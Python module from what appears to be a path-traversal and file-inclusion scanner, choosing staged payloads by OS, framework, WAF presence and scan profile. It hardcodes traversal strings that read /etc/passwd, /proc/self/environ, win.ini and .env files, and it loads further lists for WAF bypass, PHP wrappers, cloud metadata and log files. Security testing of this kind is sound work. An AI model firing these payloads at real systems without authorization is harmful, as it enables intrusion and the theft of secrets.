"""
payloads/manager.py – Adaptive Payload Manager.

Selects, prioritizes, and combines payload families based on:
  - Detected OS platform (linux, windows, unknown)
  - Detected framework (php, java, python, ruby, node, unknown)
  - WAF presence (reduces noise, prefers encoded payloads)
  - Scan profile (fast=fewer payloads, strict=everything)
  - Custom payloads file from --payloads flag

The manager uses staged payload delivery:
  Stage 1 → Quick-win payloads (most reliable, lowest noise)
  Stage 2 → Platform-specific deep payloads
  Stage 3 → Framework-specific config files
  Stage 4 → Encoding bypass variations
  Stage 5 → Advanced techniques (PHP wrappers, cloud metadata)
"""
import os
import logging
from typing import Optional

logger = logging.getLogger(__name__)

PAYLOAD_DIR = os.path.dirname(os.path.abspath(__file__))

# Payload files by category
PAYLOAD_FILES = {
    "linux":         "linux_unix.txt",
    "windows":       "windows.txt",
    "php_wrappers":  "php_wrappers.txt",
    "filter_bypass": "filter_bypass.txt",
    "cloud":         "cloud.txt",
    "frameworks":    "frameworks.txt",
    "database":      "database.txt",
    "log_files":     "log_files.txt",
    "default":       "default.txt",
}

# Quick-win payloads — run first in every scan regardless of platform
QUICK_WIN_LINUX = [
    "../etc/passwd", "../../etc/passwd", "../../../etc/passwd",
    "../../../../etc/passwd", "../../../../../etc/passwd",
    "../../../../../../etc/passwd", "/etc/passwd",
    "/proc/self/environ", "../../../../proc/self/environ",
]
QUICK_WIN_WINDOWS = [
    "../windows/win.ini", "../../windows/win.ini", "../../../windows/win.ini",
    "../../../../windows/win.ini", "../../../../../windows/win.ini",
    "../../../../../../windows/win.ini",
    "c:/windows/win.ini", "c:\\windows\\win.ini",
]
QUICK_WIN_GENERIC = [
    "../etc/passwd", "../../etc/passwd", "../../../etc/passwd",
    "../../../../etc/passwd", "/etc/passwd",
    "../windows/win.ini", "../../windows/win.ini",
    "c:/windows/win.ini", "/proc/self/environ",
    ".env", "../.env", "../../.env",
]


def _load_file(filename: str) -> list[str]:
    """Load a payload file from the payloads directory."""
    path = os.path.join(PAYLOAD_DIR, filename)
    if not os.path.exists(path):
        logger.warning(f"Payload file not found: {path}")
        return []
    payloads = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                payloads.append(line)
    return payloads


def _dedup_ordered(items: list[str]) -> list[str]:
    """Deduplicate while preserving order."""
    seen: set[str] = set()
    result = []
    for item in items:
        if item not in seen:
            seen.add(item)
            result.append(item)
    return result


def get_payloads_for_scan(
    platform: str = "unknown",
    framework: str = "unknown",
    waf_detected: bool = False,
    profile: str = "balanced",
    custom_payloads_file: Optional[str] = None,
    no_default_payloads: bool = False,
    stage: int = 0,
) -> list[str]:
    """
    Return an ordered payload list for the given context and stage.

    Stage 0 = all payloads merged (used when not doing staged delivery)
    Stage 1 = quick wins only
    Stage 2 = platform-specific
    Stage 3 = framework-specific + secrets
    Stage 4 = encoding bypass
    Stage 5 = advanced (PHP wrappers, cloud, log files)
    """
    all_payloads: list[str] = []

    if no_default_payloads:
        # Only load custom file
        if custom_payloads_file:
            return _dedup_ordered(_load_custom(custom_payloads_file))
        return []

    if stage in (0, 1):
        # Stage 1: Quick wins (always first)
        if platform == "windows":
            all_payloads.extend(QUICK_WIN_WINDOWS)
            all_payloads.extend(QUICK_WIN_GENERIC)
        elif platform == "linux":
            all_payloads.extend(QUICK_WIN_LINUX)
            all_payloads.extend(QUICK_WIN_GENERIC)
        else:
            all_payloads.extend(QUICK_WIN_GENERIC)
        if stage == 1:
            return _dedup_ordered(all_payloads)

    if stage in (0, 2):
        # Stage 2: Platform-specific deep payloads
        if platform == "windows":
            all_payloads.extend(_load_file(PAYLOAD_FILES["windows"]))
        elif platform == "linux":
            all_payloads.extend(_load_file(PAYLOAD_FILES["linux"]))
        else:
            # Both — start with Linux (more common)
            all_payloads.extend(_load_file(PAYLOAD_FILES["linux"]))
            all_payloads.extend(_load_file(PAYLOAD_FILES["windows"]))
        if stage == 2:
            return _dedup_ordered(all_payloads)

    if stage in (0, 3):
        # Stage 3: Framework configs + secrets
        all_payloads.extend(_load_file(PAYLOAD_FILES["frameworks"]))
        all_payloads.extend(_load_file(PAYLOAD_FILES["database"]))
        if stage == 3:
            return _dedup_ordered(all_payloads)

    if stage in (0, 4):
        # Stage 4: Filter bypass variations
        if waf_detected or profile in ("thorough", "strict"):
            all_payloads.extend(_load_file(PAYLOAD_FILES["filter_bypass"]))
        if stage == 4:
            return _dedup_ordered(all_payloads)

    if stage in (0, 5):
        # Stage 5: Advanced payloads
        if framework in ("php",) or profile in ("thorough", "strict"):
            all_payloads.extend(_load_file(PAYLOAD_FILES["php_wrappers"]))
        if profile in ("thorough", "strict"):
            all_payloads.extend(_load_file(PAYLOAD_FILES["log_files"]))
            all_payloads.extend(_load_file(PAYLOAD_FILES["cloud"]))
        if stage == 5:
            return _dedup_ordered(all_payloads)

    # Load default.txt as a catch-all
    all_payloads.extend(_load_file(PAYLOAD_FILES["default"]))

    # Add custom payloads last (highest specificity)
    if custom_payloads_file:
        custom = _load_custom(custom_payloads_file)
        logger.info(f"Loaded {len(custom)} custom payloads from {custom_payloads_file}")
        all_payloads.extend(custom)

    result = _dedup_ordered(all_payloads)

    # Profile-based trimming for fast scans
    if profile == "fast":
        # Keep only quick wins + platform-specific
        result = result[:60]
    elif profile == "balanced":
        result = result[:150]
    # thorough/strict/stealth/enterprise: all payloads

    logger.info(f"Payload set: {len(result)} payloads (platform={platform}, stage={stage}, profile={profile})")
    return result


def _load_custom(path: str) -> list[str]:
    """Load payloads from a user-provided file."""
    try:
        payloads = []
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            for line in fh:
                line = line.strip()
                if line and not line.startswith("#"):
                    payloads.append(line)
        return payloads
    except Exception as exc:
        logger.error(f"Failed to load custom payloads from {path}: {exc}")
        return []


def get_stage_description(stage: int) -> str:
    descriptions = {
        1: "Quick-win probes (lowest noise)",
        2: "Platform-specific deep payloads",
        3: "Framework config & secret files",
        4: "Filter bypass & encoding variations",
        5: "Advanced techniques (PHP wrappers, cloud, log files)",
    }
    return descriptions.get(stage, f"Stage {stage}")
